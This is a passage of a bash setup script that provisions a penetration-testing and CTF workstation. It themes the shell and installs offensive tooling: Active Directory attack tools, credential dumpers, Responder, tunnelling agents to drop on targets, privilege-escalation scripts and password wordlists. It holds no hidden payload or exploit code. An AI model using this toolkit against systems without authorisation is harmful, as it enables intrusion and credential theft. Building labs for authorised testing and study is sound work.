        apt-get purge -y -qq "$pkg" 2>&1 | tee -a "$LOG_FILE" || log_warn "Failed to purge $pkg"
    fi
done

# Remove Oh-My-Zsh and related files if they exist
if [[ -d "$USER_HOME/.oh-my-zsh" ]]; then
    log_info "Removing Oh-My-Zsh installation..."
    rm -rf "$USER_HOME/.oh-my-zsh"
fi

if [[ -f "$USER_HOME/.zshrc" ]]; then
    log_info "Removing .zshrc..."
    rm -f "$USER_HOME/.zshrc"
fi

if [[ -f "$USER_HOME/.zsh_history" ]]; then
    rm -f "$USER_HOME/.zsh_history"
fi

if [[ -f "$USER_HOME/.p10k.zsh" ]]; then
    rm -f "$USER_HOME/.p10k.zsh"
fi

# Clean up zsh from /etc/shells if present
if grep -q "/usr/bin/zsh" /etc/shells 2>/dev/null; then
    log_info "Removing zsh from /etc/shells..."
    sed -i '/\/usr\/bin\/zsh/d' /etc/shells
fi

log_success "ZSH completely removed and purged"

# Ensure bash is the default shell
if [[ "$(getent passwd "$USERNAME" | cut -d: -f7)" != "/bin/bash" ]]; then
    log_info "Setting bash as default shell for $USERNAME..."
    chsh -s /bin/bash "$USERNAME" 2>&1 | tee -a "$LOG_FILE"
    log_success "Bash set as default shell"
else
    log_skip "Bash already default shell"
fi

# Configure bash with HTB Pwnbox color scheme
log_info "Configuring HTB-style bash environment..."

# Add bash aliases and configuration with HTB colors
if ! grep -q "# ShellShock HTB bash configuration" "$USER_HOME/.bashrc"; then
    cat >> "$USER_HOME/.bashrc" << 'EOFBASH'

# ShellShock HTB bash configuration
export HISTSIZE=10000
export HISTFILESIZE=20000
export HISTCONTROL=ignoredups:erasedups
shopt -s histappend

# HTB Pwnbox-style prompt (green user@host, cyan path, green $)
# Format: ┌──(user㉿hostname)-[~/path]
#         └─$
PS1='\[\033[01;32m\]┌──(\[\033[01;32m\]\u\[\033[01;32m\]㉿\[\033[01;32m\]\h\[\033[01;32m\])-[\[\033[01;36m\]\w\[\033[01;32m\]]\n\[\033[01;32m\]└─\[\033[01;32m\]\$\[\033[00m\] '

# Alternative simpler HTB-style prompt (single line)
# PS1='\[\033[01;32m\]\u@\h\[\033[00m\]:\[\033[01;36m\]\w\[\033[00m\]\[\033[01;32m\]\$\[\033[00m\] '

# Enable color support
if [ -x /usr/bin/dircolors ]; then
    test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"
fi

# HTB-style LS_COLORS (green directories, cyan executables)
export LS_COLORS='di=1;32:fi=0:ln=1;36:pi=40;33:so=1;35:bd=40;33;1:cd=40;33;1:or=40;31;1:mi=1;37;41:ex=1;32:*.tar=1;31:*.tgz=1;31:*.arc=1;31:*.arj=1;31:*.taz=1;31:*.lha=1;31:*.lz4=1;31:*.lzh=1;31:*.lzma=1;31:*.tlz=1;31:*.txz=1;31:*.tzo=1;31:*.t7z=1;31:*.zip=1;31:*.z=1;31:*.dz=1;31:*.gz=1;31:*.lrz=1;31:*.lz=1;31:*.lzo=1;31:*.xz=1;31:*.zst=1;31:*.tzst=1;31:*.bz2=1;31:*.bz=1;31:*.tbz=1;31:*.tbz2=1;31:*.tz=1;31:*.deb=1;31:*.rpm=1;31:*.jar=1;31:*.war=1;31:*.ear=1;31:*.sar=1;31:*.rar=1;31:*.alz=1;31:*.ace=1;31:*.zoo=1;31:*.cpio=1;31:*.7z=1;31:*.rz=1;31:*.cab=1;31:*.wim=1;31:*.swm=1;31:*.dwm=1;31:*.esd=1;31:*.jpg=1;35:*.jpeg=1;35:*.mjpg=1;35:*.mjpeg=1;35:*.gif=1;35:*.bmp=1;35:*.pbm=1;35:*.pgm=1;35:*.ppm=1;35:*.tga=1;35:*.xbm=1;35:*.xpm=1;35:*.tif=1;35:*.tiff=1;35:*.png=1;35:*.svg=1;35:*.svgz=1;35:*.mng=1;35:*.pcx=1;35:*.mov=1;35:*.mpg=1;35:*.mpeg=1;35:*.m2v=1;35:*.mkv=1;35:*.webm=1;35:*.ogm=1;35:*.mp4=1;35:*.m4v=1;35:*.mp4v=1;35:*.vob=1;35:*.qt=1;35:*.nuv=1;35:*.wmv=1;35:*.asf=1;35:*.rm=1;35:*.rmvb=1;35:*.flc=1;35:*.avi=1;35:*.fli=1;35:*.flv=1;35:*.gl=1;35:*.dl=1;35:*.xcf=1;35:*.xwd=1;35:*.yuv=1;35:*.cgm=1;35:*.emf=1;35:*.ogv=1;35:*.ogx=1;35:*.aac=1;36:*.au=1;36:*.flac=1;36:*.m4a=1;36:*.mid=1;36:*.midi=1;36:*.mka=1;36:*.mp3=1;36:*.mpc=1;36:*.ogg=1;36:*.ra=1;36:*.wav=1;36:*.oga=1;36:*.opus=1;36:*.spx=1;36:*.xspf=1;36:'
EOFBASH
    log_success "HTB bash configuration added"
fi

# Create custom dircolors for HTB theme
cat > "$USER_HOME/.dircolors" << 'EOFDIRCOLORS'
# HTB Pwnbox color scheme
# Directory colors
DIR 01;32
# Symbolic links
LINK 01;36
# Executables
EXEC 01;32
# Archives
.tar 01;31
.tgz 01;31
.zip 01;31
.gz 01;31
# Media
.jpg 01;35
.png 01;35
.gif 01;35
EOFDIRCOLORS
chown "$USERNAME":"$USERNAME" "$USER_HOME/.dircolors"
log_success "HTB dircolors configured"

# Configure terminal profile (MATE Terminal / GNOME Terminal)
log_info "Creating HTB terminal color profile..."

# Create terminal profile configuration script
cat > "$USER_HOME/.config/htb-terminal-setup.sh" << 'EOFTERMINAL'
#!/bin/bash
# HTB Pwnbox Terminal Color Profile
# Run this script to apply HTB colors to your terminal

# Detect terminal type
if command -v mate-terminal &>/dev/null; then
    TERMINAL="mate"
elif command -v gnome-terminal &>/dev/null; then
    TERMINAL="gnome"
else
    echo "No supported terminal found (MATE or GNOME)"
    exit 1
fi

# HTB Color Scheme (Pwnbox theme)
PROFILE_NAME="HTB-Pwnbox"

if [[ "$TERMINAL" == "mate" ]]; then
    # MATE Terminal configuration
    SCHEMA="org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/"

    # Create new profile
    PROFILE_LIST=$(gsettings get org.mate.terminal.global profile-list)
    if [[ ! "$PROFILE_LIST" =~ "htb-pwnbox" ]]; then
        NEW_LIST=$(echo "$PROFILE_LIST" | sed "s/]$/, 'htb-pwnbox']/")
        gsettings set org.mate.terminal.global profile-list "$NEW_LIST"
    fi

    # HTB Colors (dark background, green/cyan text)
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ visible-name "HTB Pwnbox"
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ use-theme-colors false
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ background-color "#0a0e14"
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ foreground-color "#9fef00"
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ bold-color "#9fef00"
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ use-system-font false
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ font "Monospace 11"

    # Color palette (HTB-style)
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ palette "#0a0e14:#ff3333:#9fef00:#ffaf00:#0a84ff:#ff6ac1:#5ccfe6:#ffffff:#555555:#ff6666:#9fef00:#ffcc00:#0a84ff:#ff6ac1:#5ccfe6:#ffffff"

    echo "✓ HTB Pwnbox profile created for MATE Terminal"
    echo "  Open terminal preferences and select 'HTB Pwnbox' profile"

elif [[ "$TERMINAL" == "gnome" ]]; then
    # GNOME Terminal configuration
    PROFILE_ID=$(uuidgen)

    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/visible-name "'HTB Pwnbox'"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/use-theme-colors "false"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/background-color "'#0a0e14'"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/foreground-color "'#9fef00'"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/bold-color "'#9fef00'"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/use-system-font "false"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/font "'Monospace 11'"
    dconf write /org/gnome/terminal/legacy/profiles:/:$PROFILE_ID/palette "['#0a0e14', '#ff3333', '#9fef00', '#ffaf00', '#0a84ff', '#ff6ac1', '#5ccfe6', '#ffffff', '#555555', '#ff6666', '#9fef00', '#ffcc00', '#0a84ff', '#ff6ac1', '#5ccfe6', '#ffffff']"

    # Add to profile list
    PROFILE_LIST=$(dconf read /org/gnome/terminal/legacy/profiles:/list)
    NEW_LIST=$(echo "$PROFILE_LIST" | sed "s/]$/, '$PROFILE_ID']/")
    dconf write /org/gnome/terminal/legacy/profiles:/list "$NEW_LIST"

    echo "✓ HTB Pwnbox profile created for GNOME Terminal"
    echo "  Open terminal preferences and select 'HTB Pwnbox' profile"
fi
EOFTERMINAL

chmod +x "$USER_HOME/.config/htb-terminal-setup.sh"
chown "$USERNAME":"$USERNAME" "$USER_HOME/.config/htb-terminal-setup.sh"
log_success "HTB terminal profile script created at ~/.config/htb-terminal-setup.sh"
log_info "Run ~/.config/htb-terminal-setup.sh after first login to apply terminal colors"

# ============================================
# PHASE 7: PYTHON TOOLS
# ============================================
log_section "Phase 7: Installing Python Tools"

# Ensure pipx in PATH
export PATH="$USER_HOME/.local/bin:$PATH"

# ---------------------------------------------------------------------------
# Two tiers:
#  1. LIBRARIES (global pip) — things exploit PoCs `import`: pwntools, impacket,
#     requests... These must be importable by plain `python3`.
#  2. CLI TOOLS (pipx) — NetExec, Certipy, bloodyAD, etc. each pin their own
#     dependency versions (often a forked impacket). Installing them into the
#     system interpreter makes them fight each other and Parrot's own python3-*
#     packages, so each gets an isolated venv via pipx. This is what the
#     upstream projects themselves recommend.
# ---------------------------------------------------------------------------

# pip distribution names (not import names) — checked with `pip3 show`
PYTHON_LIBS=(
    # AD / Windows protocol libraries used by PoCs and the cloned helper repos
    "impacket" "minikerberos" "ldap3"
    # Binary exploitation
    "pwntools"
    # Crypto CTF staples
    "pycryptodome" "gmpy2" "z3-solver"
    # Network/packet crafting
    "scapy"
    # Web callbacks & scripting
    "flask" "paramiko" "PyJWT" "requests" "beautifulsoup4" "lxml"
    # Misc utilities
    "pyOpenSSL" "python-dotenv"
    # Model Context Protocol SDK (build Claude MCP servers)
    "mcp"
)

log_info "Installing Python libraries (system-wide)..."
for lib in "${PYTHON_LIBS[@]}"; do
    if pip3 show "$lib" &>/dev/null; then
        log_skip "$lib already installed"
    elif pip3 install --break-system-packages "$lib" 2>&1 | tee -a "$LOG_FILE"; then
        log_info "Installed: $lib"
    else
        log_warn "Failed to install: $lib"
    fi
done

# Migration: CLI tools that older ShellShock versions pip-installed globally now
# live in pipx. Remove the global copies so the pipx versions win on PATH.
# (open-interpreter was dropped: no release since Oct 2024, huge dep tree.)
for legacy in netexec bloodhound bloodyAD mitm6 pypykatz open-interpreter; do
    if pip3 show "$legacy" &>/dev/null; then
        log_info "Removing legacy global pip install: $legacy (moving to pipx)"
        pip3 uninstall -y --break-system-packages "$legacy" 2>&1 | tee -a "$LOG_FILE" || true
    fi
done

# pipx-based tools (isolated)
log_info "Installing pipx tools..."

if ! command_exists pipx; then
    log_warn "pipx not found, attempting to install..."
    apt-get install "${APT_OPTS[@]}" pipx 2>&1 | tee -a "$LOG_FILE" || \
    pip3 install --break-system-packages pipx 2>&1 | tee -a "$LOG_FILE" || \
    log_warn "pipx install failed — skipping pipx tools"
fi

if command_exists pipx; then
    as_user "pipx ensurepath" &>/dev/null || true

    # "package-name|install spec" — spec defaults to the package name
    PIPX_TOOLS=(
        # Active Directory
        "netexec|git+https://github.com/Pennyw0rth/NetExec"
        "impacket"                       # secretsdump.py, GetUserSPNs.py, ... (aliased in shellshock_env)
        "certipy-ad"
        "bloodyAD"
        "bloodhound-ce"                  # bloodhound-ce-python — collector for BloodHound CE (legacy bloodhound.py output won't import)
        "ldapdomaindump"
        "sprayhound"
        "mitm6"
        "coercer"                        # PetitPotam/DFSCoerce/PrinterBug in one tool
        # DonPAPI's PyPI release (2.0.1, 2024) pins impacket<0.12 / old lxml that
        # won't build on Python 3.13 — install from git; `nxc smb ... --dpapi` covers it if this fails
        "donpapi|git+https://github.com/login-securite/DonPAPI"
        "pypykatz"                       # pure-Python mimikatz: parse lsass dumps offline
        "powerview"                      # powerview.py — PowerView from Linux over LDAP
        "evil-winrm-py"                  # Python WinRM shell: NTLM/PtH/Kerberos, more stable than the gem
        "enum4linux-ng|git+https://github.com/cddmp/enum4linux-ng"
        # Shells & file transfer
        "penelope-shell-handler"         # penelope — auto-upgrading reverse shell handler
        "uploadserver"                   # python3 -m http.server with an upload endpoint
        # Web
        "git-dumper"                     # dump exposed .git directories
        "arjun"                          # HTTP parameter discovery
        # Binary exploitation
        "ROPgadget"
        "ropper"
        # Forensics
        "volatility3"
    )

    PIPX_INSTALLED=$(as_user "pipx list --short" 2>/dev/null | awk '{print tolower($1)}' || true)
    for entry in "${PIPX_TOOLS[@]}"; do
        IFS='|' read -r pkg spec <<< "$entry"
        spec="${spec:-$pkg}"
        if grep -qx "${pkg,,}" <<< "$PIPX_INSTALLED"; then
            log_skip "$pkg already installed via pipx"
        elif as_user "pipx install '$spec'" 2>&1 | tee -a "$LOG_FILE"; then
            log_info "Installed via pipx: $pkg"
        else
            log_warn "Failed to install via pipx: $pkg"
        fi
    done
else
    log_warn "Skipping pipx tools — pipx unavailable"
fi

# Playwright — browser automation for XSS-bot and headless browser challenges
log_info "Installing Playwright..."
if pip3 show playwright &>/dev/null; then
    log_skip "Playwright already installed"
else
    if pip3 install --break-system-packages playwright 2>&1 | tee -a "$LOG_FILE"; then
        log_info "Installing Playwright Chromium browser and system deps..."
        # System deps need root; the browser itself goes into the user's ~/.cache
        playwright install-deps chromium 2>&1 | tee -a "$LOG_FILE" || true
        if as_user "playwright install chromium" 2>&1 | tee -a "$LOG_FILE"; then
            log_success "Playwright + Chromium installed"
        else
            log_warn "playwright install chromium failed — run 'playwright install chromium' after login"
        fi
    else
        log_warn "Failed to install Playwright (non-critical)"
    fi
fi

# gMSADumper — Group Managed Service Account password dumping (uses global impacket/ldap3)
log_info "Installing gMSADumper..."
safe_clone "https://github.com/micahvandeusen/gMSADumper.git" "$USER_HOME/tools/repos/gMSADumper" \
    || log_warn "Failed to clone gMSADumper (non-critical)"

# PKINITtools — PKINIT / UnPAC-the-hash (completes the certipy-ad story)
log_info "Installing PKINITtools..."
if safe_clone "https://github.com/dirkjanm/PKINITtools.git" "$USER_HOME/tools/repos/PKINITtools"; then
    pip3 install --break-system-packages -r "$USER_HOME/tools/repos/PKINITtools/requirements.txt" 2>&1 | tee -a "$LOG_FILE" || \
        log_warn "PKINITtools requirements install had issues (non-critical)"
else
    log_warn "Failed to clone PKINITtools (non-critical)"
fi

# ============================================
# PHASE 8: RUBY TOOLS
# ============================================
log_section "Phase 8: Installing Ruby Tools"

RUBY_TOOLS=(
    "evil-winrm"     # classic WinRM shell (evil-winrm-py is installed via pipx as well)
    "one_gadget"
    "haiti-hash"
    "zsteg"          # PNG/BMP LSB stego detection (CTF staple)
)

for tool in "${RUBY_TOOLS[@]}"; do
    if gem list -i "$tool" &>/dev/null; then
        log_skip "$tool already installed"
    else
        if gem install --no-document "$tool" 2>&1 | tee -a "$LOG_FILE"; then
            log_info "Installed: $tool"
        else
            log_warn "Failed to install: $tool"
        fi
    fi
done

# ============================================
# PHASE 9: GO TOOLS
# ============================================
log_section "Phase 9: Installing Go Security Tools"

# Go tools with full package paths. ligolo-ng is NOT here: `go install` of it
# produces a binary literally named "proxy" and no agents — it's pulled from
# GitHub releases in Phase 10 instead (proxy + Linux/Windows agents).
declare -A GO_TOOLS=(
    ["httpx"]="github.com/projectdiscovery/httpx/cmd/httpx@latest"
    ["subfinder"]="github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"
    ["dnsx"]="github.com/projectdiscovery/dnsx/cmd/dnsx@latest"
    ["nuclei"]="github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"
    ["ffuf"]="github.com/ffuf/ffuf/v2@latest"
    ["gobuster"]="github.com/OJ/gobuster/v3@latest"
    ["kerbrute"]="github.com/ropnop/kerbrute@latest"
    ["chisel"]="github.com/jpillora/chisel@latest"
    # OOB interaction detection (like Burp Collaborator, free)
    ["interactsh-client"]="github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest"
    # Web crawler
    ["katana"]="github.com/projectdiscovery/katana/cmd/katana@latest"
    # Fast port scanner (PD suite)
    ["naabu"]="github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"
    # Pattern grep + dedupe helpers
    ["gf"]="github.com/tomnomnom/gf@latest"
    ["anew"]="github.com/tomnomnom/anew@latest"
)

# naabu needs libpcap headers to build
package_installed libpcap-dev || apt-get install "${APT_OPTS[@]}" libpcap-dev 2>&1 | tee -a "$LOG_FILE" || true

# Write the list where tools-update.sh can read it, so the updater and the
# installer never drift apart again.
SHELLSHOCK_CONF="$USER_HOME/.config/shellshock"
mkdir -p "$SHELLSHOCK_CONF"
: > "$SHELLSHOCK_CONF/go-tools.list"
for tool_name in "${!GO_TOOLS[@]}"; do
    echo "$tool_name ${GO_TOOLS[$tool_name]%@latest}" >> "$SHELLSHOCK_CONF/go-tools.list"
done
sort -o "$SHELLSHOCK_CONF/go-tools.list" "$SHELLSHOCK_CONF/go-tools.list"
chown -R "$USERNAME":"$USERNAME" "$SHELLSHOCK_CONF"

# Older ShellShock versions built ligolo-ng's proxy via go install as ~/go/bin/proxy
[[ -f "$USER_HOME/go/bin/proxy" ]] && rm -f "$USER_HOME/go/bin/proxy" && log_info "Removed legacy ~/go/bin/proxy (ligolo-ng now installed from releases)"

# Linking nuclei/httpx with parallel jobs can need >4 GB; on small VMs the
# linker got OOM-killed ("link: signal: killed"). Build one package at a time
# and add a temporary swapfile when RAM is tight and there's no swap.
MEM_KB=$(awk '/MemTotal/ {print $2}' /proc/meminfo)
GO_BUILD_ENV=""
TEMP_SWAP=""
if (( MEM_KB < 8000000 )); then
    GO_BUILD_ENV="GOFLAGS=-p=1"
    if [[ -z "$(swapon --noheadings 2>/dev/null)" ]]; then
        TEMP_SWAP=/swapfile.shellshock
        log_info "Low RAM ($((MEM_KB / 1024)) MB) and no swap — adding a temporary 4 GB swapfile for Go builds"
        if fallocate -l 4G "$TEMP_SWAP" 2>/dev/null || dd if=/dev/zero of="$TEMP_SWAP" bs=1M count=4096 status=none; then
            chmod 600 "$TEMP_SWAP" && mkswap "$TEMP_SWAP" >/dev/null && swapon "$TEMP_SWAP" || { rm -f "$TEMP_SWAP"; TEMP_SWAP=""; }
        else
            TEMP_SWAP=""
        fi
    fi
fi

log_info "Installing Go tools (this may take a while)..."
for tool_name in "${!GO_TOOLS[@]}"; do
    tool_path="${GO_TOOLS[$tool_name]}"
    if [[ -f "$USER_HOME/go/bin/$tool_name" ]]; then
        log_skip "$tool_name already installed"
    else
        log_info "Installing $tool_name..."
        if as_user "export PATH=/usr/local/go/bin:\$HOME/go/bin:\$PATH $GO_BUILD_ENV && go install $tool_path" 2>&1 | tee -a "$LOG_FILE"; then
            log_success "$tool_name installed"
        else
            log_warn "Failed to install $tool_name"
        fi
    fi
done

if [[ -n "$TEMP_SWAP" ]]; then
    swapoff "$TEMP_SWAP" 2>/dev/null && rm -f "$TEMP_SWAP" && log_info "Removed temporary swapfile"
fi

# ============================================
# PHASE 10: REPOSITORIES, WORDLISTS & QUICK ACCESS
# ============================================
log_section "Phase 10: Repositories, Wordlists & Quick Access"

# Clone essential repositories
REPOS=(
    "https://github.com/swisskyrepo/PayloadsAllTheThings.git|PayloadsAllTheThings"
    # Responder — not pip-installable; aliased in shellshock_env (needs root)
    "https://github.com/lgandx/Responder.git|Responder"
    # PEASS-ng for easy updates (linpeas/winpeas source)
    "https://github.com/peass-ng/PEASS-ng.git|PEASS-ng"
)
# penelope and enum4linux-ng are now pipx installs; pwndbg uses its official
# installer below. Existing clones from older versions are left in place.

log_info "Cloning essential repositories..."
for repo_entry in "${REPOS[@]}"; do
    IFS='|' read -r url name <<< "$repo_entry"
    safe_clone "$url" "$USER_HOME/tools/repos/$name" || true
done

# Responder Python deps (netifaces, aioquic) — the distro package covers these
# when available, otherwise install from its requirements.txt
if [[ -f "$USER_HOME/tools/repos/Responder/requirements.txt" ]]; then
    pip3 install --break-system-packages -r "$USER_HOME/tools/repos/Responder/requirements.txt" 2>&1 | tee -a "$LOG_FILE" \
        || log_warn "Responder requirements had issues (non-critical)"
fi

# SecLists — prefer the distro package (installed in Phase 3 when available) and
# symlink it; only git-clone when the package doesn't exist. Doing both, as older
# versions did, left ~2 GB of duplicate wordlists on disk.
SECLISTS_PATH="$USER_HOME/tools/repos/SecLists"
if [[ -e "$SECLISTS_PATH" ]]; then
    log_skip "SecLists already present at $SECLISTS_PATH"
elif [[ -d /usr/share/seclists ]]; then
    ln -s /usr/share/seclists "$SECLISTS_PATH"
    log_success "SecLists linked from distro package (/usr/share/seclists)"
else
    log_info "SecLists distro package unavailable — cloning (large download)..."
    safe_clone "https://github.com/danielmiessler/SecLists.git" "$SECLISTS_PATH" || log_warn "SecLists clone failed"
fi

# Create quick-access wordlist symlinks for common fuzzing tasks
log_info "Creating wordlist quick-access symlinks..."
link_wordlist() {
    local src="$SECLISTS_PATH/$1" dest="$USER_HOME/wordlists/$2"
    [[ -f "$src" ]] && ln -sfn "$src" "$dest"
    return 0
}
# Directory/file fuzzing
link_wordlist "Discovery/Web-Content/common.txt"                                   common-dirs.txt
link_wordlist "Discovery/Web-Content/big.txt"                                      big-dirs.txt
link_wordlist "Discovery/Web-Content/raft-medium-directories.txt"                  medium-dirs.txt
link_wordlist "Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt" dirbuster-medium.txt
link_wordlist "Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt"  dirbuster-small.txt
# Parameter fuzzing
link_wordlist "Discovery/Web-Content/burp-parameter-names.txt"                     params.txt
# Subdomain / vhost enumeration
link_wordlist "Discovery/DNS/subdomains-top1million-5000.txt"                      subdomains-5k.txt
link_wordlist "Discovery/DNS/subdomains-top1million-20000.txt"                     subdomains-20k.txt
link_wordlist "Discovery/DNS/namelist.txt"                                         vhosts.txt

chown -h "$USERNAME":"$USERNAME" "$USER_HOME/wordlists"/*.txt 2>/dev/null || true
log_success "Wordlist quick-access symlinks created"
if [[ ! -L "$USER_HOME/wordlists/SecLists" ]]; then
    ln -s "$SECLISTS_PATH" "$USER_HOME/wordlists/SecLists"
    log_info "Symlinked SecLists to wordlists directory"
fi

# rockyou.txt — from the distro 'wordlists' package, falling back to SecLists' copy
if [[ -s "$USER_HOME/wordlists/rockyou.txt" ]]; then
    log_skip "rockyou.txt already present"
elif [[ -f /usr/share/wordlists/rockyou.txt.gz ]]; then
    gunzip -c /usr/share/wordlists/rockyou.txt.gz > "$USER_HOME/wordlists/rockyou.txt"
    log_success "rockyou.txt extracted"
elif [[ -f /usr/share/wordlists/rockyou.txt ]]; then
    cp /usr/share/wordlists/rockyou.txt "$USER_HOME/wordlists/rockyou.txt"
    log_success "rockyou.txt copied"
elif [[ -f "$SECLISTS_PATH/Passwords/Leaked-Databases/rockyou.txt.tar.gz" ]]; then
    tar -xzf "$SECLISTS_PATH/Passwords/Leaked-Databases/rockyou.txt.tar.gz" -C "$USER_HOME/wordlists/" \
        && log_success "rockyou.txt extracted from SecLists" || log_warn "Could not extract rockyou.txt"
else
    log_warn "rockyou.txt not found (install the 'wordlists' package or SecLists)"
fi
chown "$USERNAME":"$USERNAME" "$USER_HOME/wordlists/rockyou.txt" 2>/dev/null || true

# Download PEAS + target-side binaries
log_info "Downloading target-side scripts and binaries..."
SCRIPTS_DIR="$USER_HOME/tools/scripts"
mkdir -p "$SCRIPTS_DIR"

fetch_script() {
    # fetch_script <url> <filename> [executable]
    local url="$1" out="$SCRIPTS_DIR/$2"
    if [[ -s "$out" ]]; then
        log_skip "$2 already present"
        return 0
    fi
    if curl -fsSL --retry 3 --connect-timeout 30 "$url" -o "$out"; then
        [[ "${3:-}" == "x" ]] && chmod +x "$out"
        log_success "$2 downloaded"
    else
        rm -f "$out"
        log_warn "Failed to download $2"
    fi
}
fetch_script "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh"     linpeas.sh x
fetch_script "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe" winpeas.exe
fetch_script "https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64"       pspy64 x

# ligolo-ng — proxy for this box + agents to drop on Linux/Windows targets
LIGOLO_DIR="$USER_HOME/tools/ligolo-ng"
mkdir -p "$LIGOLO_DIR"
if [[ -x "$LIGOLO_DIR/proxy" ]]; then
    log_skip "ligolo-ng already present"
else
    log_info "Downloading ligolo-ng (proxy + agents)..."
    for spec in "proxy_.*_linux_amd64\\.tar\\.gz$|proxy" "agent_.*_linux_amd64\\.tar\\.gz$|agent" "agent_.*_windows_amd64\\.zip$|agent.exe"; do
        IFS='|' read -r pattern binary <<< "$spec"
        archive="/tmp/ligolo-$binary.pkg"
        if gh_release_download "nicocha30/ligolo-ng" "$pattern" "$archive"; then
            extract_dir=$(mktemp -d)
            if [[ "$pattern" == *zip* ]]; then unzip -q -o "$archive" -d "$extract_dir"; else tar -xzf "$archive" -C "$extract_dir"; fi
            found=$(find "$extract_dir" -type f -name "$binary" | head -n1)
            [[ -n "$found" ]] && install -m 755 "$found" "$LIGOLO_DIR/$binary" || log_warn "ligolo-ng $binary not found in archive"
            rm -rf "$extract_dir" "$archive"
        fi
    done
    [[ -x "$LIGOLO_DIR/proxy" ]] && ln -sfn "$LIGOLO_DIR/proxy" /usr/local/bin/ligolo-proxy && log_success "ligolo-ng installed (ligolo-proxy; agents in ~/tools/ligolo-ng)"
fi

# chisel — Linux binary to upload to targets (the local one comes from go install)
if [[ ! -s "$SCRIPTS_DIR/chisel" ]]; then
    if gh_release_download "jpillora/chisel" "linux_amd64\\.gz$" /tmp/chisel_linux.gz; then
        gunzip -c /tmp/chisel_linux.gz > "$SCRIPTS_DIR/chisel" && chmod +x "$SCRIPTS_DIR/chisel" && log_success "chisel (linux target binary) downloaded"
        rm -f /tmp/chisel_linux.gz
    fi
else
    log_skip "chisel (linux target binary) already present"
fi

# stegseek — fast steghide bruteforcer (unmaintained since 2021 but still the best at its job)
if ! command_exists stegseek; then
    log_info "Downloading stegseek..."
    if gh_release_download "RickdeJager/stegseek" "stegseek.*\\.deb$" /tmp/stegseek.deb; then
        apt-get install "${APT_OPTS[@]}" /tmp/stegseek.deb 2>&1 | tee -a "$LOG_FILE" \
            && log_success "stegseek installed" || log_warn "stegseek .deb failed to install (dependency mismatch on this distro?)"
        rm -f /tmp/stegseek.deb
    fi
else
    log_skip "stegseek already installed"
fi

# rustscan — distro package first (Phase 3), else the release binary. Since
# 2.4.x the GitHub release ships zipped archives, not a bare .deb.
if ! command_exists rustscan; then
    log_info "Downloading rustscan..."
    if gh_release_download "RustScan/RustScan" "x86_64-linux-rustscan.*\\.zip$" /tmp/rustscan.zip; then
        extract_dir=$(mktemp -d)
        unzip -q -o /tmp/rustscan.zip -d "$extract_dir"
        for tarball in "$extract_dir"/*.tar.gz; do [[ -f "$tarball" ]] && tar -xzf "$tarball" -C "$extract_dir"; done
        found=$(find "$extract_dir" -type f -name rustscan | head -n1)
        if [[ -n "$found" ]]; then
            install -m 755 "$found" /usr/local/bin/rustscan && log_success "rustscan installed"
        else
            log_warn "rustscan binary not found in release archive"
        fi
        rm -rf "$extract_dir" /tmp/rustscan.zip
    fi
else
    log_skip "rustscan already installed"
fi

# feroxbuster — recursive web content discovery
if ! command_exists feroxbuster; then
    log_info "Downloading feroxbuster..."
    if gh_release_download "epi052/feroxbuster" "x86_64-linux-feroxbuster\\.tar\\.gz$" /tmp/feroxbuster.tar.gz; then
        tar -xzf /tmp/feroxbuster.tar.gz -C /usr/local/bin feroxbuster \
            && chmod +x /usr/local/bin/feroxbuster && log_success "feroxbuster installed" \
            || log_warn "feroxbuster extraction failed"
        rm -f /tmp/feroxbuster.tar.gz
    fi
else
    log_skip "feroxbuster already installed"
fi

# BloodHound CE — bloodhound-cli manages the Docker Compose stack.
# Not started here (it pulls ~1 GB of images and prints a one-time admin
# password); run `bh-up` the first time you need it.
BH_DIR="$USER_HOME/tools/bloodhound"
mkdir -p "$BH_DIR"
if [[ -x "$BH_DIR/bloodhound-cli" ]]; then
    log_skip "bloodhound-cli already present"
elif curl -fsSL --retry 3 "https://github.com/SpecterOps/bloodhound-cli/releases/latest/download/bloodhound-cli-linux-amd64.tar.gz" -o /tmp/bh-cli.tar.gz; then
    tar -xzf /tmp/bh-cli.tar.gz -C "$BH_DIR" && chmod +x "$BH_DIR/bloodhound-cli" \
        && log_success "bloodhound-cli installed (~/tools/bloodhound) — run 'bh-up' to start BloodHound CE" \
        || log_warn "bloodhound-cli extraction failed"
    rm -f /tmp/bh-cli.tar.gz
else
    log_warn "Failed to download bloodhound-cli (non-critical)"
fi

chown -R "$USERNAME":"$USERNAME" "$SCRIPTS_DIR" "$LIGOLO_DIR" "$BH_DIR"

# ligolo's TUN setup needs CAP_NET_ADMIN. Must run AFTER the chown above —
# changing a file's owner clears its capabilities.
if [[ -x "$LIGOLO_DIR/proxy" ]]; then
    setcap cap_net_admin+ep "$LIGOLO_DIR/proxy" 2>/dev/null \
        && log_success "ligolo-ng proxy granted cap_net_admin (no sudo needed)" \
